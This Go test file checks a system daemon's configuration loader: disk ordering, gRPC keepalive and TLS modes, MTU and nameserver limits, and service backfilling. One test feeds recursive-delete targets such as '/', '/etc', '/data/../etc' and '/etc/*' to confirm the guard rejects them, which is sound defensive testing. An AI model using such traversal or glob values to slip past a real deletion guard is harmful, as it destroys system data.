	path := filepath.Join(dir, "systemcore.toml")
	if err := os.WriteFile(path, raw, 0o644); err != nil {
		t.Fatal(err)
	}
	store, err := config.New(path, filepath.Join(dir, "setting.toml"))
	if err != nil {
		t.Fatalf("no disks was rejected: %v", err)
	}
	if got := store.Params().Monitor.Disk; len(got) != 0 {
		t.Errorf("Disk = %v, want empty", got)
	}
	if got := store.Params().DiskNames(); len(got) != 0 {
		t.Errorf("DiskNames() = %v, want empty", got)
	}
}

// TestDiskNamesFollowDeclarationOrder: disks are reported in the order they
// are written, not the order a map happens to iterate in.
func TestDiskNamesFollowDeclarationOrder(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}
	raw := withDisks(t, base, "[monitor.disk.zeta]\nmount = \"/z\"\n\n"+
		"[monitor.disk.alpha]\nmount = \"/a\"\n\n"+
		"[monitor.disk.mid]\nmount = \"/m\"\n\n")
	dir := t.TempDir()
	path := filepath.Join(dir, "systemcore.toml")
	if err := os.WriteFile(path, raw, 0o644); err != nil {
		t.Fatal(err)
	}
	store, err := config.New(path, filepath.Join(dir, "setting.toml"))
	if err != nil {
		t.Fatal(err)
	}
	want := []string{"zeta", "alpha", "mid"}
	if got := store.Params().DiskNames(); !equal(got, want) {
		t.Errorf("DiskNames() = %v, want %v", got, want)
	}
}

// disk is a [monitor.disk.<alias>] table with its mount, for withDisks.
func disk(alias, mount string) string {
	return "[monitor.disk." + alias + "]\nmount = \"" + mount + "\"\n\n"
}

// withDisks replaces every [monitor.disk.*] table in raw with tables, written
// right after service_check_interval so they stay inside [monitor].
func withDisks(t *testing.T, raw []byte, tables string) []byte {
	t.Helper()
	if !diskTableRE.Match(raw) {
		t.Fatal("no [monitor.disk.*] table to replace")
	}
	raw = diskTableRE.ReplaceAllLiteral(raw, nil)
	loc := serviceIntervalLineRE.FindIndex(raw)
	if loc == nil {
		t.Fatal("no service_check_interval line to anchor the disk tables on")
	}
	out := append([]byte(nil), raw[:loc[1]]...)
	out = append(out, "\n\n"+tables...)
	return append(out, raw[loc[1]:]...)
}

var (
	diskTableRE           = regexp.MustCompile(`(?m)^\[monitor\.disk\.[^\]\n]*\]\n(?:mount[ \t]*=.*\n)?`)
	serviceIntervalLineRE = regexp.MustCompile(`(?m)^service_check_interval[ \t]*=.*$`)
)

// TestDeleteTargetsAreGuarded covers reset.*.targets, the only values in the
// file that name something this daemon deletes recursively.
//
// It pins the protected-path list and the ".." refusal together with the
// value-shape rules, because the guard is only as good as the case nobody
// thought to try.
//
// A target is used literally, so "*" is not a wildcard but a component that
// matches nothing: "/data/*" would be a reset that silently wipes nothing, and
// "/etc/*" would slip past the protected list, which compares by equality.
// Glob characters are refused for that reason.
func TestDeleteTargetsAreGuarded(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}

	for _, tc := range []struct {
		target string
		want   string // "" means it should load
	}{
		{"/data", ""},
		{"/data/test.json", ""},
		{"/var/lib/app", ""}, // a path under a protected dir is fine; the dir itself is not

		// The protected list, and the spellings that clean down onto it.
		{"/", "system directory"},
		{"/etc", "system directory"},
		{"/usr", "system directory"},
		{"/var", "system directory"},
		{"/home", "system directory"},
		{"/etc/", "system directory"},
		{"/etc/.", "system directory"},
		{"//etc", "system directory"},

		// Traversal, and a name that merely contains "..".
		{"/data/../etc", "system directory"}, // cleans onto a protected dir
		{"/data/../cache", "must not contain '..'"},
		{"/data/..foo", "must not contain '..'"},

		// Patterns. Nothing expands them, so each of these is a silent no-op.
		{"/data/*", `must not contain "*"`},
		{"/etc/*", `must not contain "*"`}, // the protected-list bypass
		{"/*", `must not contain "*"`},
		{"/data/?", `must not contain "?"`},
		{"/data/[a-c]", `must not contain "["`},

		// Shape.
		{"data", "must be an absolute path"},
		{"/data/", "not in canonical form"},
		{"/data//x", "not in canonical form"},
		{"/data/./x", "not in canonical form"},
		{"/data/a b", "whitespace or control characters"},
		{"/data/a\nb", "whitespace or control characters"},
		{"", "is empty"},
	} {
		line := []byte("targets = [" + strconv.Quote(tc.target) + "]")
		raw := targetsLineRE.ReplaceAllLiteral(base, line)
		if !bytes.Contains(raw, line) {
			t.Fatalf("could not rewrite targets for %q", tc.target)
		}
		dir := t.TempDir()
		path := filepath.Join(dir, "systemcore.toml")
		if err := os.WriteFile(path, raw, 0o644); err != nil {
			t.Fatal(err)
		}
		_, err := config.New(path, filepath.Join(dir, "setting.toml"))
		switch {
		case tc.want == "" && err != nil:
			t.Errorf("targets = [%q] was rejected: %v", tc.target, err)
		case tc.want != "" && err == nil:
			t.Errorf("targets = [%q] was accepted, want rejected", tc.target)
		case tc.want != "" && !strings.Contains(err.Error(), tc.want):
			t.Errorf("targets = [%q]\n got: %v\nwant it to contain: %s", tc.target, err, tc.want)
		}
	}
}

var targetsLineRE = regexp.MustCompile(`(?m)^targets[ \t]*=.*$`)

// TestKeepaliveIsValidated covers the three durations handed to grpc's
// KeepaliveParams and KeepaliveEnforcementPolicy.
//
// Zero is the case worth pinning. It is not "off" to grpc-go: a zero field is
// replaced by grpc's own default — 2h for Time, 20s for Timeout, 5m for MinTime
// — so leaving one out would not disable keepalive, it would quietly run a
// value three orders of magnitude from the rest of the block. And grpc raises a
// server ping interval below one second up to one second, so anything under
// that is not the value that runs either.
func TestKeepaliveIsValidated(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}

	for _, tc := range []struct {
		field string
		re    *regexp.Regexp
		val   string
		want  string // "" means it should load
	}{
		{"time", keepaliveTimeLineRE, "10s", ""}, // the shipped value
		{"time", keepaliveTimeLineRE, "1s", ""},  // exactly grpc's floor
		{"time", keepaliveTimeLineRE, "2h", ""},
		{"time", keepaliveTimeLineRE, "999ms", "grpc raises anything below 1s"},
		{"time", keepaliveTimeLineRE, "0s", "must be positive"},
		{"time", keepaliveTimeLineRE, "-1s", "must be positive"},

		{"timeout", keepaliveTimeoutLineRE, "3s", ""},
		{"timeout", keepaliveTimeoutLineRE, "500ms", ""}, // no grpc floor on this one
		{"timeout", keepaliveTimeoutLineRE, "0s", "must be positive"},
		{"timeout", keepaliveTimeoutLineRE, "-3s", "must be positive"},

		{"min_time", keepaliveMinTimeLineRE, "5s", ""},
		{"min_time", keepaliveMinTimeLineRE, "5m", ""},
		{"min_time", keepaliveMinTimeLineRE, "0s", "must be positive"},
		{"min_time", keepaliveMinTimeLineRE, "-5s", "must be positive"},
	} {
		line := []byte(tc.field + " = '" + tc.val + "'")
		raw := tc.re.ReplaceAllLiteral(base, line)
		if !bytes.Contains(raw, line) {
			t.Fatalf("could not rewrite keepalive.%s for %q", tc.field, tc.val)
		}
		dir := t.TempDir()
		path := filepath.Join(dir, "systemcore.toml")
		if err := os.WriteFile(path, raw, 0o644); err != nil {
			t.Fatal(err)
		}
		_, err := config.New(path, filepath.Join(dir, "setting.toml"))
		switch {
		case tc.want == "" && err != nil:
			t.Errorf("keepalive.%s = %q was rejected: %v", tc.field, tc.val, err)
		case tc.want != "" && err == nil:
			t.Errorf("keepalive.%s = %q was accepted, want rejected", tc.field, tc.val)
		case tc.want != "" && !strings.Contains(err.Error(), tc.want):
			t.Errorf("keepalive.%s = %q\n got: %v\nwant it to contain: %s",
				tc.field, tc.val, err, tc.want)
		}
	}
}

// TestTLSModeIsValidated: the mode is stated, and only the paths it uses are
// read. A path the mode does not use is ignored even when it points nowhere, so
// switching modes is a one-word edit; a path it does use has to name a regular
// file, so clearing client_ca under mtls is a load error rather than a quiet
// fall back to accepting any client.
func TestTLSModeIsValidated(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	base, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}
	fixtures := t.TempDir()
	realFile := filepath.Join(fixtures, "cert.pem")
	if err := os.WriteFile(realFile, []byte("x"), 0o644); err != nil {
		t.Fatal(err)
	}
	// How an ACME client leaves a rotated certificate: a symlink to the
	// current file. Stat follows it, and that is wanted.
	link := filepath.Join(fixtures, "live.pem")
	if err := os.Symlink(realFile, link); err != nil {
		t.Fatal(err)
	}
	const nowhere = "/nowhere/x.pem"

	load := func(raw []byte) (*config.Store, error) {
		dir := t.TempDir()
		path := filepath.Join(dir, "systemcore.toml")
		if err := os.WriteFile(path, raw, 0o644); err != nil {
			t.Fatal(err)
		}
		return config.New(path, filepath.Join(dir, "setting.toml"))
	}

	for _, tc := range []struct {
		mode, cert, key, clientCA string
		want                      string // "" means it should load
	}{
		{"plaintext", "", "", "", ""}, // the shipped form
		{"plaintext", nowhere, nowhere, nowhere, ""},
		{"", nowhere, nowhere, nowhere, ""}, // empty is plaintext

		{"tls", realFile, realFile, "", ""},
		{"tls", realFile, realFile, nowhere, ""}, // client_ca unused
		{"tls", link, link, "", ""},
		{"tls", realFile, "", "", "server.grpc.tls.key"},
		{"tls", "", realFile, "", "server.grpc.tls.cert"},
		{"tls", nowhere, nowhere, "", "not readable"},
		{"tls", fixtures, realFile, "", "not a regular file"},

		{"mtls", realFile, realFile, realFile, ""},
		{"mtls", realFile, realFile, "", "server.grpc.tls.client_ca"},
		{"mtls", realFile, realFile, nowhere, "server.grpc.tls.client_ca"},
		{"mtls", realFile, realFile, fixtures, "server.grpc.tls.client_ca"},
		{"mtls", "", realFile, realFile, "server.grpc.tls.cert"},

		{"TLS", realFile, realFile, realFile, "server.grpc.tls.mode"}, // case-sensitive
		{"ssl", realFile, realFile, realFile, "server.grpc.tls.mode"},
	} {
		raw := tlsModeLineRE.ReplaceAllLiteral(base, []byte(`mode = "`+tc.mode+`"`))
		raw = tlsCertLineRE.ReplaceAllLiteral(raw, []byte(`cert = "`+tc.cert+`"`))
		raw = tlsKeyLineRE.ReplaceAllLiteral(raw, []byte(`key = "`+tc.key+`"`))
		raw = tlsClientCALineRE.ReplaceAllLiteral(raw, []byte(`client_ca = "`+tc.clientCA+`"`))
		s, err := load(raw)
		desc := fmt.Sprintf("mode=%q cert=%q key=%q client_ca=%q", tc.mode, tc.cert, tc.key, tc.clientCA)
		switch {
		case tc.want == "" && err != nil:
			t.Errorf("%s was rejected: %v", desc, err)
		case tc.want != "" && err == nil:
			t.Errorf("%s was accepted, want rejected", desc)
		case tc.want != "" && !strings.Contains(err.Error(), tc.want):
			t.Errorf("%s\n got: %v\nwant it to contain: %s", desc, err, tc.want)
		case tc.want == "" && tc.mode == "":
			if got := s.Params().Server.GRPC.TLS.EffectiveMode(); got != "plaintext" {
				t.Errorf("%s: EffectiveMode() = %q, want \"plaintext\"", desc, got)
			}
		}
	}

	// With no TCP listener the whole block is unused, so even mtls with
	// nothing behind it loads.
	raw := listenLineRE.ReplaceAllLiteral(base, []byte(`listen = ""`))
	raw = unixSocketLineRE.ReplaceAllLiteral(raw, []byte(`unix_socket = "/run/systemcore/grpc.sock"`))
	raw = tlsModeLineRE.ReplaceAllLiteral(raw, []byte(`mode = "mtls"`))
	raw = tlsCertLineRE.ReplaceAllLiteral(raw, []byte(`cert = "`+nowhere+`"`))
	raw = tlsKeyLineRE.ReplaceAllLiteral(raw, []byte(`key = "`+nowhere+`"`))
	raw = tlsClientCALineRE.ReplaceAllLiteral(raw, []byte(`client_ca = "`+nowhere+`"`))
	if _, err := load(raw); err != nil {
		t.Errorf("listen empty, mode = mtls, paths nowhere was rejected: %v", err)
	}

	// Leaving the line out is the same as leaving it empty.
	if !tlsModeLineRE.Match(base) {
		t.Fatal("no mode line to remove")
	}
	raw = tlsModeLineRE.ReplaceAllLiteral(base, nil)
	raw = tlsCertLineRE.ReplaceAllLiteral(raw, []byte(`cert = "`+nowhere+`"`))
	s, err := load(raw)
	if err != nil {
		t.Fatalf("no mode line, cert=%q was rejected: %v", nowhere, err)
	}
	if got := s.Params().Server.GRPC.TLS.EffectiveMode(); got != "plaintext" {
		t.Errorf("no mode line: EffectiveMode() = %q, want \"plaintext\"", got)
	}
}

var (
	keepaliveTimeLineRE    = regexp.MustCompile(`(?m)^time[ \t]*=.*$`)
	keepaliveTimeoutLineRE = regexp.MustCompile(`(?m)^timeout[ \t]*=[ \t]*'3s'[ \t]*$`)
	keepaliveMinTimeLineRE = regexp.MustCompile(`(?m)^min_time[ \t]*=.*$`)
	tlsModeLineRE          = regexp.MustCompile(`(?m)^mode[ \t]*=.*$`)
	tlsCertLineRE          = regexp.MustCompile(`(?m)^cert[ \t]*=.*$`)
	tlsKeyLineRE           = regexp.MustCompile(`(?m)^key[ \t]*=.*$`)
	tlsClientCALineRE      = regexp.MustCompile(`(?m)^client_ca[ \t]*=.*$`)
)

// TestMTURange: 0 or no line at all means "leave the NIC alone"; anything set
// has to be a value the kernel can carry a datagram with.
func TestMTURange(t *testing.T) {
	store, _, _ := newStore(t)
	base, err := store.Export()
	if err != nil {
		t.Fatal(err)
	}
	ips := settingIPsLineRE.Find(base)
	if ips == nil {
		t.Fatal("no ips line in the seeded setting")
	}
	for _, tc := range []struct {
		mtu  string
		want string // "" = accepted
	}{
		{"67", "network.interface.mgmt.mtu 67 is outside 68..65536"},
		{"65537", "network.interface.mgmt.mtu 65537 is outside 68..65536"},
		{"68", ""},
		{"65536", ""},
		{"0", ""},
		{"", ""}, // no mtu line
	} {
		raw := base
		if tc.mtu != "" {
			line := append(append([]byte(nil), ips...), []byte("\nmtu = "+tc.mtu)...)
			raw = settingIPsLineRE.ReplaceAllLiteral(base, line)
		}
		err := store.Validate(raw)
		switch {
		case tc.want == "" && err != nil:
			t.Errorf("mtu %q: rejected: %v", tc.mtu, err)
		case tc.want != "" && (err == nil || !strings.Contains(err.Error(), tc.want)):
			t.Errorf("mtu %q: got %v, want it to contain %q", tc.mtu, err, tc.want)
		}
	}
}

// TestNameserverCap: INV-16 allows five nameservers.
func TestNameserverCap(t *testing.T) {
	store, _, _ := newStore(t)
	base, err := store.Export()
	if err != nil {
		t.Fatal(err)
	}
	five := `nameservers = ['1.1.1.1', '1.0.0.1', '8.8.8.8', '8.8.4.4', '9.9.9.9']`
	if err := store.Validate(settingNameserversLineRE.ReplaceAllLiteral(base, []byte(five))); err != nil {
		t.Errorf("five nameservers: %v", err)
	}
	six := `nameservers = ['1.1.1.1', '1.0.0.1', '8.8.8.8', '8.8.4.4', '9.9.9.9', '149.112.112.112']`
	err = store.Validate(settingNameserversLineRE.ReplaceAllLiteral(base, []byte(six)))
	if err == nil || !strings.Contains(err.Error(), "dns.nameservers has 6 entries; at most 5") {
		t.Errorf("six nameservers: got %v", err)
	}
}

// TestReservedVarCannotBeDeclared: update_time is the renderer's own; a
// declared var of that name could never reach the template.
func TestReservedVarCannotBeDeclared(t *testing.T) {
	_, paramsPath, _ := newStore(t)
	raw, err := os.ReadFile(paramsPath)
	if err != nil {
		t.Fatal(err)
	}
	raw = append(raw, "\n[service.ntp.vars.update_time]\ntype = \"string\"\n"...)
	if err := os.WriteFile(paramsPath, raw, 0o644); err != nil {
		t.Fatal(err)
	}
	_, err = config.New(paramsPath, filepath.Join(t.TempDir(), "setting.toml"))
	if err == nil || !strings.Contains(err.Error(), `service.ntp.vars.update_time: "update_time" is reserved`) {
		t.Errorf("got %v, want the reserved-name error", err)
	}
}

// TestControlledServiceIsBackfilled: a control = true service missing from the
// setting gets its [default_setting] block and the file is rewritten (INV-05).
func TestControlledServiceIsBackfilled(t *testing.T) {
	store, paramsPath, settingPath := newStore(t)
	raw, err := store.Export()
	if err != nil {
		t.Fatal(err)
	}
	// Drop [service.snmp] and its subtables, however the encoder laid them out.
	var stripped []byte
	skipping := false
	for _, line := range bytes.SplitAfter(raw, []byte("\n")) {
		if bytes.HasPrefix(line, []byte("[")) {
			skipping = bytes.HasPrefix(line, []byte("[service.snmp]")) || bytes.HasPrefix(line, []byte("[service.snmp."))
		}
		if !skipping {
			stripped = append(stripped, line...)
		}
	}
	if bytes.Contains(stripped, []byte("[service.snmp")) || !bytes.Contains(raw, []byte("[service.snmp")) {
		t.Fatalf("could not remove [service.snmp] from:\n%s", raw)
	}
	if err := os.WriteFile(settingPath, stripped, 0o644); err != nil {
		t.Fatal(err)
	}

	reloaded, err := config.New(paramsPath, settingPath)
	if err != nil {
		t.Fatal(err)
	}
	names, werr := reloaded.Backfilled()
	if werr != nil || !equal(names, []string{"snmp"}) {
		t.Errorf("Backfilled = %v, %v; want [snmp]", names, werr)
	}
	svc, ok := reloaded.Setting().Service["snmp"]
	if !ok || !svc.Enabled || svc.Vars["community"] != "change_me_public_community" {
		t.Errorf("snmp = %+v, %v; want the default_setting block", svc, ok)
	}
	onDisk, err := os.ReadFile(settingPath)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Contains(onDisk, []byte("[service.snmp]")) {
		t.Error("the backfilled block was not written back")
	}

	// A file that already has every block is left alone.
	again, err := config.New(paramsPath, settingPath)
	if err != nil {
		t.Fatal(err)
	}
	if names, _ := again.Backfilled(); len(names) != 0 {
		t.Errorf("second load backfilled %v", names)
	}
}

// TestInvalidIsMarked: the server tells the caller's mistakes from the host's
// by ErrInvalid, so every validation and parse failure must carry it and an
// apply failure must not.
func TestInvalidIsMarked(t *testing.T) {
	store, _, _ := newStore(t)
	err := store.Update(func(s *config.Setting) error {
		s.Hostname.Hostname = "not a hostname"
		return nil
	}, nil)
	if !errors.Is(err, config.ErrInvalid) {
		t.Errorf("validation failure: %v is not ErrInvalid", err)
	}
	for _, raw := range []string{"", "not = [toml", "[hostname]\nhostname = 'bad name'\n"} {
		if err := store.Validate([]byte(raw)); !errors.Is(err, config.ErrInvalid) {
			t.Errorf("Validate(%q): %v is not ErrInvalid", raw, err)
		}
	}
	boom := errors.New("iptables failed")
	err = store.Update(func(*config.Setting) error { return nil }, func(*config.Setting) error { return boom })
	if !errors.Is(err, boom) || errors.Is(err, config.ErrInvalid) {
		t.Errorf("apply failure: %v", err)
	}
}
